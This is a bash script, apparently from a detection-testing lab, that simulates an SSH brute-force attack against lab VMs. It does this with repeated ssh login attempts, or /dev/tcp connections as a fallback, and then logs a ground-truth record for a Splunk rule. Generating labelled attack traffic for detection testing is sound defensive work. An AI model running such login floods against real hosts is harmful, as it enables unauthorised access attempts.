#!/usr/bin/env bash
# Attack script: Basic - SSH Brute Force (run on VM1 Kali -> VM3/VM4, or VM6 -> VM4)
# Triggers: detections/basic-attack-rules/ssh-brute-force.spl
#
# Usage:
#   bash attacks/basic/run_ssh_bruteforce.sh [--target IP] [--src IP] [--attempts N] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

TARGET="$VM3_IP"
SRC_LABEL="$VM1_IP"
ATTEMPTS=12
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --target) TARGET="${2:-$VM3_IP}"; shift 2 ;;
    --src) SRC_LABEL="${2:-$VM1_IP}"; shift 2 ;;
    --attempts) ATTEMPTS="${2:-12}"; shift 2 ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help)
      echo "Usage: $0 [--target IP] [--src IP] [--attempts N] [--gt-file PATH]"
      exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

EPISODE_ID="ep-basic-sshbrute-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "[Basic SSH Brute Force] episode=$EPISODE_ID src=$SRC_LABEL target=$TARGET:22 attempts=$ATTEMPTS"

for ((i = 1; i <= ATTEMPTS; i++)); do
  if command -v ssh >/dev/null 2>&1; then
    ssh -o BatchMode=yes -o ConnectTimeout=1 -o StrictHostKeyChecking=no \
      -o PasswordAuthentication=yes "labuser@${TARGET}" exit 2>/dev/null || true
  else
    timeout 1 bash -c "exec 3<>/dev/tcp/${TARGET}/22" 2>/dev/null || true
  fi
done

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"basic","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"ssh_brute_force_%s_attempts"}\n' \
  "$EPISODE_ID" "$START_TIME" "$END_TIME" "$SRC_LABEL" "$TARGET" "$ATTEMPTS" >> "$GT_FILE"
log "[Basic SSH Brute Force] done; ground_truth appended to $GT_FILE"
